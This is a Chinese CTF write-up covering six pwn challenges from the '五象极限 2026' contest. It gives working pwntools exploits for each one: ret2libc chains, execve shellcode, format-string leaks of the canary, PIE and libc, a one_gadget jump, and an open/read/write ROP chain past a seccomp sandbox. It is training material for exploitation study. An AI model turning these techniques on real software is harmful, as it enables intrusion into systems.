+++
date = '2026-12-07T11:49:36+08:00'
draft = false
title = '五象极限 2026'
tags = ["pwn","Buffer Overflow","fmt","ret2libc","ORW","ret2shellcode"]
categories = ["CTF","WP"]
summary = ""
series = ["比赛WP"]
series_order = 5
+++

## The door

### 基本信息

保护情况：

```python
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

PIE没开

```c
int func()
{
  _BYTE s[80]; // [rsp+0h] [rbp-50h] BYREF

  memset(s, 0, sizeof(s));
  setvbuf(_bss_start, 0LL, 2, 0LL);
  fflush(_bss_start);
  puts("Welcome to Five Elements Limit!!!");
  read(0, s, 0x100uLL);
  return puts("Try again!!");
}
```

给了一次读入的机会，明显存在`栈溢出`
由于没给后门，考虑`ret2libc`
所以思路就是先泄露puts的got表地址，计算`libc基址`，然后回到`func`二次读入`system("/bin/sh")`

### EXP

```python
from pwn import *
#io = process("./ez_libc")
io = remote("nc1.ctfplus.cn", 41943)
elf = ELF('./ez_libc')
libc = ELF("./libc.so.6")
#attach(io)
ret = 0x40101a
rdi = 0x4011B6
pl1 = b'a'*88 + p64(ret) + p64(rdi) + p64(elf.got.puts) + p64(elf.plt.puts) + p64(elf.sym.func)
io.recvuntil(b'Welcome to Five Elements Limit!!!')
io.send(pl1)


io.recvuntil(b'Try again!!')
io.recvline()
data = u64(io.recvn(6).ljust(8,b'\x00'))
success(hex(data))
libc_base = data - libc.sym.puts
success(hex(libc_base))
system = libc_base + libc.sym.system
binsh = libc_base + next(libc.search(b"/bin/sh\x00"))

pl2 = b'a'*88 + p64(rdi) + p64(binsh) + p64(system)
io.recvuntil(b'Welcome to Five Elements Limit!!!')
io.send(pl2)

io.interactive()

```

## short shellcode

### 基本信息

开了`PIE`保护

```python
Arch:       amd64-64-little
RELRO:      Full RELRO
Stack:      No canary found
NX:         NX unknown - GNU_STACK missing
PIE:        PIE enabled
Stack:      Executable
RWX:        Has RWX segments
Stripped:   No
```

```c
__int64 init()
{
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  srand(1u);
  return 0LL;
}
```

这里随机数种子设为`1`

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init();
  hey();
  gift();
  if ( (unsigned int)gate() )
  {
    vuln();
    return 0;
  }
  else
  {
    puts("wrong magic, no performance for you.");
    return 1;
  }
}
```

先看`vuln`，这里会给出栈的地址，同时给了溢出的机会

```c
ssize_t vuln()
{
  _BYTE buf[32]; // [rsp+0h] [rbp-20h] BYREF

  printf("on stage at :%p\n", buf);
  return read(0, buf, 0x30uLL);
}
```

这个`gate`函数是进入`vuln`的前提，一个随机数的生成逻辑，范围在0~999之间
猜对了就可以进入`vuln`利用栈溢出漏洞

```c
_BOOL8 gate()
{
  char s[40]; // [rsp+0h] [rbp-30h] BYREF
  int v2; // [rsp+28h] [rbp-8h]
  int v3; // [rsp+2Ch] [rbp-4h]

  v3 = rand() % 1000;
  printf("guess my magic (0~999): ");
  fflush(stdout);
  if ( !fgets(s, 32, stdin) )
    return 0LL;
  v2 = strtoul(s, 0LL, 10);
  return v2 == v3;
}
```

所以大体思路是，先过随机数的判断进入`vuln`，然后利用给的`buf`地址，以`buf`为起点，布置`shellcode`，到`rbp`最多只能写`0x20`个字节，然后覆盖`旧rbp`，再覆盖返回地址为`shellcode`起始地址就可以`get shell`了

### EXP

```python
from pwn import *
import ctypes
context(arch='amd64', os='linux', log_level='info')
io = remote('nc1.ctfplus.cn',14640)
#io = process('./gift')
elf = ELF('./gift')
so = ELF('./libc.so.6')
libc = ctypes.CDLL('libc.so.6')
libc.srand(1)
num = libc.rand()%1000
io.recvuntil(b'guess my magic (0~999): ')
io.sendline(str(num).encode())
io.recvuntil(b':')
buf = int(io.recvn(14),16)
success(hex(buf))

sc = asm('''
        xor    rsi, rsi
        push   rsi
        movabs rdi, 0x68732f6e69622f
        push   rdi
        push   rsp
        pop    rdi
        push   0x3b
        pop    rax
        cdq
        syscall
        ''')
print(len(sc))

payload = sc
payload += b'A' * (40 - len(sc))
payload += p64(buf)

io.send(payload)
io.interactive()

```

## ez_random

### 基本信息

题目分为两阶段
第一阶段是`50道`计算题，正则捕获加循环就能解决
第二阶段是连续预测`10个`随机数，随机数种子设为0，范围在0~999999

```c
int stage2()
{
  int v1; // [rsp+Ch] [rbp-54h] BYREF
  _BYTE buf[72]; // [rsp+10h] [rbp-50h] BYREF
  int v3; // [rsp+58h] [rbp-8h]
  int i; // [rsp+5Ch] [rbp-4h]

  puts("=== Stage 2: Predictable Random ===");
  srand(0);
  puts("Guess 10 numbers in [0, 999999].\n");
  for ( i = 1; i <= 10; ++i )
  {
    v3 = rand() % 1000000;
    printf("Guess #%d: ", i);
    if ( (unsigned int)__isoc99_scanf("%d", &v1) != 1 )
      exit(1);
    if ( v3 != v1 )
    {
      printf("Wrong! Secret was %d\n", v3);
      exit(1);
    }
  }
  puts("\nStage 2 passed! One last thing...");
  getchar();
  printf("Say something: ");
  read(0, buf, 0x100uLL);
  return puts("Bye!");
}
```

两关都通过后可以进行一次读入，存在栈溢出，且恰好给了后门
大体思路就是如此

### EXP

```python
from pwn import *
import re,ctypes
#context.log_level = 'debug'
io = process("chal")
io = remote('nc1.ctfplus.cn', 21003)
elf = ELF('./chal')
so = ELF('./libc.so.6')
libc = ctypes.CDLL('libc.so.6')
libc.srand(0)

#io = remote("ip", port)
def calc(a, op, b):
    a, b = int(a), int(b)
    if op == '+':
        return a + b
    elif op == '-':
        return a - b
    elif op == '*':
        return a * b
    elif op == '/':
        return int(a / b)


io.recvuntil(b'Answer the following 50 questions\n')
io.recvline()
for i in range(50):
    line = io.recvline().decode()
    m = re.search(r'Q\d+:\s*(-?\d+)\s*([+\-*/])\s*(-?\d+)\s*=',line)
    ans = calc(m.group(1),m.group(2),m.group(3))
    io.sendline(str(ans).encode())
io.recvuntil(b'Guess 10 numbers in [0, 999999].\n')
io.recvline()
for i in range(10):
    io.recvuntil(b':')
    num = libc.rand()%1000000
    io.sendline(str(num).encode())
backdoor = 0x4010f0
ret = 0x401016
io.recvuntil(b'Say something: ')
pl = b'a'*0x58 + p64(ret) + p64(backdoor)
io.send(pl)
io.interactive()

```

## ez_ogg

### 基本信息



```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _QWORD v4[7]; // [rsp+8h] [rbp-38h] BYREF

  v4[4] = __readfsqword(0x28u);
  init(argc, argv, envp);
  if ( (unsigned int)gate() )
  {
    printf("index (0/1/2) then address: ");
    __isoc99_scanf("%ld", v4);
    if ( v4[0] <= 2uLL )
    {
      __isoc99_scanf("%ld", &v4[v4[0] + 1]);
      __asm { retn }
    }
    return 1;
  }
  else
  {
    puts("nope.");
    return 1;
  }
}
```

`init`里面给了`puts`的地址，可以用来算`libc基址`

```c
int init()
{
  setvbuf(_bss_start, 0LL, 2, 0LL);
  setvbuf(stdin, 0LL, 1, 0LL);
  return printf("gift: %p\n", &puts);
}
```

`gate`里面读一行, 求和 `%256` 要为 0，我们直接发空行即可

```c
_BOOL8 gate()
{
  int i; // [rsp+8h] [rbp-58h]
  char v2; // [rsp+Ch] [rbp-54h]
  char s[72]; // [rsp+10h] [rbp-50h] BYREF
  unsigned __int64 v4; // [rsp+58h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  v2 = 0;
  printf("verify: give me chars summing to 0 (mod 256): ");
  if ( !fgets(s, 64, stdin) )
    return 0LL;
  for ( i = 0; s[i] && s[i] != 10; ++i )
    v2 += s[i];
  return v2 == 0;
}
```

接下来需要我们输入`0/1/2`，放到`v4[0]`,然后往`v4[v4[0] + 1]`再读入一个字节，并且要求转为长整型整数，很显然`ROP链`无法构造，考虑`one_gadget`打法

```c
0xe3b01 execve("/bin/sh", r15, rdx)
constraints:
  [r15] == NULL || r15 == NULL || r15 is a valid argv
  [rdx] == NULL || rdx == NULL || rdx is a valid envp

0xe3b04 execve("/bin/sh", rsi, rdx)
constraints:
  [rsi] == NULL || rsi == NULL || rsi is a valid argv
  [rdx] == NULL || rdx == NULL || rdx is a valid envp

0xe3bf0 execve("/bin/sh", r15, r12)
constraints:
  [r15] == NULL || r15 == NULL || r15 is a valid argv
  [r12] == NULL || r12 == NULL || r12 is a valid envp

0x107eda posix_spawn(rsp+0x64, "/bin/sh", [rsp+0x38], 0, rsp+0x70, environ)
constraints:
  [rsp+0x70] == NULL || {[rsp+0x70], [rsp+0x78], [rsp+0x80], [rsp+0x88], ...} is a valid argv
  [rsp+0x38] == NULL || (s32)[[rsp+0x38]+0x4] <= 0x0
```

我们看一下`__isoc99_scanf("%ld", &v4[v4[0] + 1]);__asm { retn }`部分的汇编，`retn`时已经将`r15`和`r12`自身异或置为`0`，所以第一个就恰好符合要求
```c
.text:000000000040136B loc_40136B:                             ; CODE XREF: main+87↑j
.text:000000000040136B                 mov     rdx, [rbp+var_38]
.text:000000000040136F                 lea     rax, [rbp+var_30]
.text:0000000000401373                 shl     rdx, 3
.text:0000000000401377                 add     rax, rdx
.text:000000000040137A                 mov     rsi, rax
.text:000000000040137D                 lea     rdi, aLd        ; "%ld"
.text:0000000000401384                 mov     eax, 0
.text:0000000000401389                 call    ___isoc99_scanf
.text:000000000040138E                 mov     rax, [rbp+var_38]
.text:0000000000401392                 mov     rcx, [rbp+rax*8+var_30]
.text:0000000000401397                 xor     r15, r15
.text:000000000040139A                 xor     r12, r12
.text:000000000040139D                 xor     rsi, rsi
.text:00000000004013A0                 xor     rdx, rdx
.text:00000000004013A3                 mov     rax, rcx
.text:00000000004013A6                 push    rax
.text:00000000004013A7                 retn 
```

### EXP

```python
from pwn import *

context.arch = "amd64"
context.log_level = "info"

elf  = ELF('./pwn')
libc = ELF('./libc.so.6')   
#io = process(['./ld-2.31.so', '--library-path', '.', './pwn'])
io = remote('nc1.ctfplus.cn', 32078)

io.recvuntil(b'gift: ')
leak = int(io.recvn(14), 16)               
success(f'puts leak = {hex(leak)}')

libc_base = leak - libc.sym.puts
success(f'libc base = {hex(libc_base)}')

io.recvuntil(b'(mod 256): ')
io.sendline(b'')
io.recvuntil(b'index (0/1/2) then address: ')

# main 在跳转前做了: xor r15,r15 / xor r12,r12 / xor rsi,rsi / xor rdx,rdx
# 正好满足 one_gadget 约束, 所以不需要 ROP, 一次跳转就够
one_gadget = libc_base + 0xe3b01    # execve("/bin/sh", r15, rdx) ; r15 = rdx = 0
success(f'one_gadget = {hex(one_gadget)}')

io.sendline(b'0')                   
io.sendline(str(one_gadget).encode())    # address 是 scanf("%ld") -> 必须是十进制
io.interactive()

```

## fmt_pie_libc

### 基本信息

保护情况：

```c
Arch:       amd64-64-little
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
```

`vuln`里面利用一次格式化字符串漏洞把`canary`，`pie`和`libc基址`全部泄露，利用gdb动调注意好偏移即可
第二阶段利用`gets`的栈溢出漏洞直接ROP链打穿

```c
unsigned __int64 vuln()
{
  char s[136]; // [rsp+0h] [rbp-90h] BYREF
  unsigned __int64 v2; // [rsp+88h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  memset(s, 0, 0x80uLL);
  puts("What's your name?\n");
  read(0, s, 0x7FuLL);
  printf("Hello, ");
  printf(s);
  puts("Leave a message:\n");
  gets(s);
  puts("Message saved!\n");
  return v2 - __readfsqword(0x28u);
}
```

### EXP

```python
from pwn import *
#io = process('./attachment')
io = remote('nc1.ctfplus.cn', 34576)
elf = ELF('./attachment')
libc = ELF('./libc.so.6')
#gdb.attach(io)
#pause()
pl1 = b'%27$p-%31$p-%23$p-'
io.send(pl1)

data1 = int(io.recvuntil(b'-')[-13:-1],16)
libc_base = data1 - 0x2a1ca
success(hex(libc_base))

data2 = int(io.recvuntil(b'-')[-13:-1],16)
pie = data2 - 0x133e
success(hex(pie))

data3 = int(io.recvuntil(b'-')[-17:-1],16)
canary = data3
success(hex(canary))

binsh = libc_base + next(libc.search(b'/bin/sh\x00'))
system = libc_base + libc.sym.system
rdi = 0x10c08d + libc_base
ret = 0x101a + pie
pl2 = b'a'*0x88 + p64(canary) + p64(0) + p64(ret) + p64(rdi) + p64(binsh) + p64(system)
io.sendline(pl2)
io.recvuntil(b'Leave a message:')

io.interactive()

```

## fmt_cache

### 基本信息

保护情况：

```c
Arch:       amd64-64-little
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
Debuginfo:  Yes
```

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  char *note; // [rsp+8h] [rbp-128h]
  __int64 check; // [rsp+18h] [rbp-118h]
  char fmtbuf[264]; // [rsp+20h] [rbp-110h] BYREF
  unsigned __int64 v6; // [rsp+128h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  setup();
  note = (char *)malloc(0x20uLL);
  if ( !note )
    bye();
  memset(note, 0, 0x20uLL);
  memcpy(note, "hello", 6uLL);
  puts(note);
  do
  {
    menu();
    if ( read_ulong() == 1 )
    {
      if ( check == printf_plt() )
        gift();
      else
        puts("no");
    }
    else
    {
      write(1, "fmt> ", 5uLL);
      read_n(fmtbuf, 0x100uLL);
      printf(fmtbuf);
      puts(&s_);
    }
    --tickets;
  }
  while ( tickets > 0 );
  if ( gfp )
  {
    fclose(gfp);
    gfp = 0LL;
  }
  bye();
}
```

这里在堆上分配了`0x20`的内存（实际上时`0x30`），返回`指针note`，这块空间写的是`字符串"hello"`
程序给了我们`7次`循环交互，每个循环有两钟选择：

- 选择`非1`就是普通的格式化字符串漏洞，用来泄露信息与改写（偏移是`10`）；
- 选择`1`会比较栈上变量`check`与`printf`的地址，如果相等就进入`gift`

`printf_plt() `实际上是个返回 `printf@plt `地址的函数（`PIE+0x1180`）。 只要用格式化字符串把 `printf@plt` 的地址写到 `check`，再选 `1` 就能进入 `gift()`

```c
void __cdecl gift()
{
  char flag[136]; // [rsp+0h] [rbp-90h] BYREF
  unsigned __int64 v1; // [rsp+88h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  gfp = fopen("./flag", "r");
  if ( gfp )
  {
    memset(flag, 0, 0x80uLL);
    fgets(flag, 128, gfp);
    memset(flag, 0, 0x80uLL);
  }
  else
  {
    puts("no flag");
  }
}
```

`gift`里面打开`flag文件`往`缓冲区flag数组`里面读入`128个字节`，然后全部`清零`，退出
栈上的 `flag` 数组确实被清空了，但 `flag` 不只在栈上。`fgets` 是`标准 IO 函数`，它在把数据拷贝到 `flag 数组`之前，会先读进 `FILE 结构体`的`堆缓冲区`。第二个 `memset` 只清了栈上的那份`副本`

`fgets` 实际的数据流

```txt
./flag 文件
   │  read(3, ...)          ← 内核，读进 FILE 的缓冲区
   ▼
FILE 的堆缓冲区
  gfp->_IO_buf_base  (≈ note+0x210，0x1000 字节)
   │  _IO_getline / memcpy  ← 再从缓冲区拷贝到调用者的数组
   ▼
gift() 栈上的 char flag[128]   ← 第二个 memset 清的是这个
```

所以：

```c
memset(flag, 0, 0x80);          // 清栈上的局部数组（初始化，其实马上被覆盖）
fgets(flag, 128, gfp);          // 文件 -> FILE堆缓冲区 -> 栈数组
memset(flag, 0, 0x80);          // 只清栈数组，堆缓冲区原封不动
```

`fgets` 不是 read，它不会直接从 fd 读到栈数组；即使第一次读，`glibc` 也会先 read() 到 `_IO_buf_base` 指向的堆内存，再从那里 copy 到 flag

至于为什么为什么 gfp 会有缓冲，在`setup()` 里：

```c
setvbuf(stdin,  NULL, 2, 0);   // _IONBF，无缓冲
setvbuf(stdout, NULL, 2, 0);
setvbuf(stderr, NULL, 2, 0);
```

只对 `stdin/stdout/stderr` 设了`无缓冲`，`gfp = fopen("./flag", "r")` 是新的 `FILE`，仍然是默认的`全缓冲`，所以有 `0x1000` 的堆缓冲区。这也是题目“IO 缓存的小把戏”的来源：如果 gfp 也是 `_IONBF`，`fgets` 才会直接读进栈数组，这个 `leak` 就不成立了

堆布局是：

```c
note              heap+0x000   0x20 的 malloc（"hello"）
FILE 结构体       heap+0x030
FILE 缓冲区       heap+0x210   ← flag 在这里
```

`fgets` 之后 flag 留在 `note+0x210`，所以最后一步不是读 `note`（那里是 "hello"），而是：

```python
pl2 = b'%26$s'.ljust(0x80, b'A') + p64(note + 0x210)
%s 从 note+0x210 开始打印，就得到 flag。只要还没走到 fclose(gfp)，这块缓冲区就一直有效
```

这里给出栈上各个变量的相对位置

```c
-0000000000000128     char *note;
-0000000000000120     unsigned __int64 op;
-0000000000000118     __int64 check;
-0000000000000110     char fmtbuf[264];
-0000000000000008     _QWORD var_8;
+0000000000000000     _QWORD __saved_registers;
+0000000000000008     _UNKNOWN *__return_address;
+0000000000000010
```

### 思路

1. 选 2，发 `%2$p|%7$p|%49$p`： 得到 `fmtbuf、note、PIE 基址`
2. 选 2，构造格式化字符串把 `PIE+0x1180` 按 `8` 个字节写到 `fmtbuf-8`(这个位置是`check`)
3. 选 1：`check` 命中，`gift()` 把 `flag` 读进堆上的 `stdio` 缓冲区
4. 选 2，发 `%26$s + 填充 + p64(note+0x210)`，把 `flag` 打印出来
一共用 `4` 次机会（共 `7` 次）

### EXP

```python
from pwn import *
#context.log_level = 'debug'
elf = ELF("./fmt_cache")
io = process("./fmt_cache")
#io = remote("nc1.ctfplus.cn", 22715)
context.arch = 'amd64'


io.recvuntil(b'>')
io.sendline(b'2')
io.recvuntil(b'>')
#gdb.attach(io)
io.sendline(b'%2$p|%7$p|%49$p')
io.recvuntil(b'0x')
fmtbuf = int(io.recvn(12),16)

io.recvuntil(b'0x')
note = int(io.recvn(12),16)

io.recvuntil(b'0x')
pie = int(io.recvn(12),16) - 0x1627
success(f'fmtbuf = {hex(fmtbuf)}')
success(f'note = {hex(note)}')
success(f'pie = {hex(pie)}')
gdb.attach(io)
printf = pie + 0x1180
pl1 = fmtstr_payload(10, {fmtbuf-0x8:printf},write_size='byte')
io.recvuntil(b'>')
io.sendline(b'2')
io.recvuntil(b'>')
io.sendline(pl1)
#gdb.attach(io)
io.recvuntil(b'>')
io.sendline(b'1')


pl2 = b'%26$s'.ljust(0x80, b'A') + p64(note + 0x210)
io.recvuntil(b'>')
io.sendline(b'2')
io.recvuntil(b'fmt> ')
io.sendline(pl2)

io.interactive()
```

这里对脚本做出一些补充

1. `%26$s` 里的 26
参数编号规则
printf(fmtbuf) 调用时：

```c
rdi = 格式串本身，不算可变参数
rsi = %1$p
rdx = %2$p
rcx = %3$p
r8 = %4$p
r9 = %5$p
[rsp] = %6$p
[rsp+8] = %7$p
……
[rsp+0x20] = %10$p
```

而反汇编里 `printf` 调用点 `rsp = rbp-0x130`，`fmtbuf = rbp-0x110`，所以：

`fmtbuf = rsp + 0x20 = 第 10 个参数`

即：

`第 N 个参数 = fmtbuf + 8 * (N - 10)`

把指针放到 `fmtbuf+0x80`
payload 结构是：

```python
b'%26$s'.ljust(0x80, b'A') + p64(note + 0x210)
p64(note+0x210) 从 fmtbuf+0x80 开始，于是它的参数号：
```

`N = 10 + 0x80 / 8 = 10 + 16 = 26`

所以用 `%26$s`，`printf` 就会把 `fmtbuf+0x80` 处的 `8` 字节当作指针，去读 `note+0x210`。

> 为什么是 `0x80`：只要 `8` 字节对齐、并且放在格式串文本之后就行。放 `0x88` 就是 `%27$s`，放 `0x90` 就是 `%28$s`。选 `0x80` 是因为 `%26$s` 只有 `5` 字节，前面留 `128` 字节足够放格式串和填充，同时整个 payload 不超过 `read_n` 的 `0x100`
> 不能放在 `fmtbuf+0`：那样地址字节里的 `\x00` 会让 `printf` 在解析到 `%26$s` 之前就停住

2. 为什么是 `note + 0x210`
`note` = `malloc(0x20)` 是程序里第一次堆分配，后面 `gift()` 里 `fopen` 和第一次 `fgets` 会依次在它后面分配。gdb 里直接看堆：

```c
p/x (char*)note
# 0x555555559010
call (void)gift()
p/x (char*)gfp
# 0x555555559040
p/x (char*)gfp->_IO_buf_base
# 0x555555559220
p/x (char*)note + 0x210
# 0x555555559220      ← 完全一致
```

对应的 `chunk` 布局：

```c
0x...9000:  size 0x31                  ← note chunk 头，chunk 大小 0x30
0x...9010:  "hello"                    ← note 数据（malloc(0x20)）
0x...9030:  size 0x1e1                 ← FILE chunk 头，chunk 大小 0x1e0
0x...9040:  _IO_FILE 结构体            ← gfp
0x...9210:  size 0x1011                ← stdio 缓冲区 chunk 头，大小 0x1010
0x...9220:  "FLAG{...}\n"              ← gfp->_IO_buf_base，即 note+0x210
```

从 `note`（数据起点）开始加法：

```txt
note 数据区剩下的 0x20 字节
+ FILE chunk 的 0x1e0
+ stdio 缓冲区 chunk 的 0x10 头部
= 0x210
```

逐项解释：

- `note` 的 `chunk` 总大小是 `0x30`：`0x10 头 + 0x20` 数据，所以下一个 `chunk` 头在 `note+0x20`。
- `fopen` 的 `FILE` 大小 `sizeof(struct _IO_FILE_plus)` 约 `0x1d8``，malloc` 后 `chunk` 大小 `0x1e0`，所以下一个 `chunk` 头在 `note+0x20+0x1e0 = note+0x200`
- `fgets` 第一次读会触发 `_IO_doallocbuf`，按文件的 `st_blksize`（普通文件是 4096）`malloc(0x1000)``，chunk` 头在 `note+0x200`，数据在 n`ote+0x210`

为什么这块里有 flag
`fgets(flag, 128, gfp)` 的数据流是：

```c
read(3, gfp->_IO_buf_base, 0x1000)   ← flag 先到 note+0x210
        ↓
_IO_getline 从 buffer 拷到栈上的 flag[128]
        ↓
memset(栈上的 flag, 0, 0x80)          ← 只清栈
```

所以 `gfp->_IO_buf_base`（`note+0x210`）里的内容从头到尾没被擦过，`%s` 从那里读就是 `flag`

## 塔菲的漂流瓶

### 基本信息

看下沙箱，`execve和execveat`加入了黑名单被ban了，考虑`ORW`
> 为什么不能直接 shellcode？
.bss 没有执行权限（checksec：NX enabled，LOAD 段是 RW）
泄漏 `libc` 后直接用 `libc` 的 `open/read/write` 做 `ROP` `ORW`（不用 shellcode）

```c
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x07 0xc000003e  if (A != ARCH_X86_64) goto 0009
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0005
 0004: 0x15 0x00 0x04 0xffffffff  if (A != 0xffffffff) goto 0009
 0005: 0x15 0x02 0x00 0x0000003b  if (A == execve) goto 0008
 0006: 0x15 0x01 0x00 0x00000142  if (A == execveat) goto 0008
 0007: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0008: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0009: 0x06 0x00 0x00 0x00000000  return KILL
```

给了`两次`读入的机会，第一次往`bss`上读入`0x100个字节`，可以用来构造`ROP`链
`第二次`往缓冲区读入 `0x28` 个字节，除了覆盖`rbp`和`返回地址`，还`多0x8`个字节

```c
ssize_t vuln()
{
  _BYTE buf[16]; // [rsp+0h] [rbp-10h] BYREF

  printf(&format);
  read(0, &buf_, 0x100uLL);
  printf(&format_);
  return read(0, buf, 0x28uLL);
}
```

### EXP

```python
from pwn import *
context.arch = 'amd64'
context.log_level = 'info'
elf = ELF("./taffy")
libc = ELF("./libc.so.6")
#io = process("./taffy")
io = remote("nc1.ctfplus.cn", 24339)
vuln = 0x40125d
rdi = 0x401256
rsp = 0x401258
ret = 0x40101a
bss1 = 0x408060  # 第一次 read 的目标
bss2 = 0x404200  # bss上面重找的一段
chain2 = bss1 + 0x40   # flag存放的位置
fmt = bss1 + 0xe0
flagpath = bss1 + 0xf0
printf = 0x401120
payload1 = flat([
            rdi,fmt,printf,
            ret,vuln,elf.got.puts,
            ])
payload1  = payload1.ljust(0xE0, b'\x00') + b'leak<%7$s>end\x00'
payload1  = payload1.ljust(0x100, b'\x00')
io.recvuntil(b': ')
io.send(payload1)

payload2 = b'A'*0x10 + p64(0) + p64(rsp) + p64(bss1)    
io.recvuntil(b': ')
io.send(payload2)     # 这里去执行布置在bss1上面的ROP链

data = io.recvuntil(b'>end')
puts = u64(data.split(b'leak<')[1].split(b'>end')[0].ljust(8, b'\x00'))
libc_base = puts - libc.sym.puts
success(f'libc_base = {hex(libc_base)}')

read = libc_base + libc.sym.read
open = libc_base + libc.sym.open
write = libc_base + libc.sym.write
rsi  = libc_base + 0x2be51
rdx_rbx = libc_base + 0x90469


rop = [
        rdi,flagpath,
        rsi,0,
        open,             # open("/flag",0)
        rdi,3,
        rsi,bss2,
        rdx_rbx,0x100,0,
        read,             # read(3,bss2,0x100)
        rdi,1,
        rsi,bss2,
        rdx_rbx,0x100,0,
        write             # write(1,bss2,0x100)
        ]
payload3 = flat(
            b'a'*8,             # bss1 + 0x0
            0x401296,           # bss1 + 0x8    vuln里第一个read的下一条指令
            b'\x00'*0x30,       # bss1 + 0x10   填充，后面会被第 4 步覆盖
            rop,                # bss1 + 0x40 = chain2
            )
payload3  = payload3.ljust(0xF0, b'\x00') + b'/flag\x00'  # bss1 + 0xf0   open 的路径字符串
payload3  = payload3.ljust(0x100, b'\x00')
io.recvuntil(b': ')
io.send(payload3)


payload4 = flat([b'a'*0x10,0,rsp,chain2])  # 写入的 0x408070~0x408097，正好恢复被第3步覆盖的 saved rbp / ret，又不会碰到 0x4080A0 的链

io.recvuntil(b': ')
io.send(payload4)

io.interactive()

```

解释一下脚本

1. 为什么是 `%7$s`？

```python
chain1 = flat([rdi,fmt,printf,ret,vuln,elf.got.puts,])
```

`ret` 到 printf 时 rsp 指向那个 `ret`，`8(rsp)=vuln`（第 6 个变参）、`16(rsp)=puts@got`（第 7 个）。中间那个 `ret` 是为了 16 字节对齐，不然 printf 内部 movaps 直接崩

泄漏后回到 `vuln` 收第二轮输入

2. 为什么read的第一个参数设置为3？

`open("/flag", 0)` -> `read(3, 0x404200, 0x100)` -> `write(1, 0x404200, 0x100)`
`fd` 是 `3` 因为 `main` 开头 `close(3..9)`

```c
__int64 __fastcall main(int a1, char **a2, char **a3)
{
  int fd; // [rsp+Ch] [rbp-4h]

  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  for ( fd = 3; fd <= 9; ++fd )
    close(fd);
  sub_4012C3();
  puts(&s);
  vuln();
  return 0LL;
}
```

因为 `main` 开头 `close(3..9)`

本题也许还可以先泄漏 `libc → ROP` 调 `mprotect(0x408000,0x1000,7)` → 跳 `shellcode` 做 `ORW`，可以尝试
